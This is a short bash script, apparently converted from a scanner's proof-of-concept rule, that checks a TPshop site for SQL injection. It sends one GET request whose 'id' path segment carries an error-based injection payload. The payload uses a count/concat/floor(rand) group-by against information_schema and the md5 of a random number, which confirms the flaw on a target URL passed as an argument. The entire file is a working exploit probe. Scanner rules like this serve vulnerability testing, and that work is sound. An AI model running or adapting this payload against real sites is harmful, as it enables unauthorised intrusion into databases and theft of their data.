#!/bin/bash
# Converted from pocs\tpshop-sqli.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/mobile/index/index2/id/1) and (select 1 from (select count(*),concat(0x716b627671,(select md5($r)),0x716b627671,floor(rand(0)*2))x from information_schema.tables group by x)a)--"
